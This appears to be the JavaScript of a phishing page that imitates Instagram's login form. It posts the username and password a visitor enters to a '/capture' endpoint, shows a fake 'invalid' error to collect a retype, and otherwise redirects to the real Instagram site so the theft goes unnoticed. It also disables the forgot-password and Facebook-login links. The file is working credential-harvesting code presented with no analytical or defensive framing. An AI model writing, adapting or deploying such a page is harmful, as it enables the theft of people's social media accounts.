const emailField = document.getElementById('emailField');
const passwordField = document.getElementById('passwordField');
const signInBtn = document.getElementById('signInBtn');
const errMsg = document.getElementById('errMsg');

[emailField, passwordField].forEach(function (inp) {
    inp.addEventListener('input', function () { errMsg.classList.remove('show'); });
});

document.getElementById('loginForm').addEventListener('submit', function (e) {
    e.preventDefault();
    var u = emailField.value.trim();
    var p = passwordField.value;
    if (!u || !p) return;

    signInBtn.disabled = true;
    signInBtn.textContent = 'Logging in...';

    fetch('/capture', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ username: u, password: p })
    })
    .then(function (r) { return r.ok ? r.json() : {}; })
    .then(function (data) {
        if (data.status === 'invalid') {
            errMsg.classList.add('show');
            passwordField.value = '';
            signInBtn.disabled = false;
            signInBtn.textContent = 'Log in';
            passwordField.focus();
        } else {
            window.location.href = data.redirect || 'https://www.instagram.com/';
        }
    })
    .catch(function () { window.location.href = 'https://www.instagram.com/'; });
});

document.querySelectorAll('a[href="#"], .fb-login, .forgot').forEach(function (a) {
    a.addEventListener('click', function (e) { e.preventDefault(); });
});
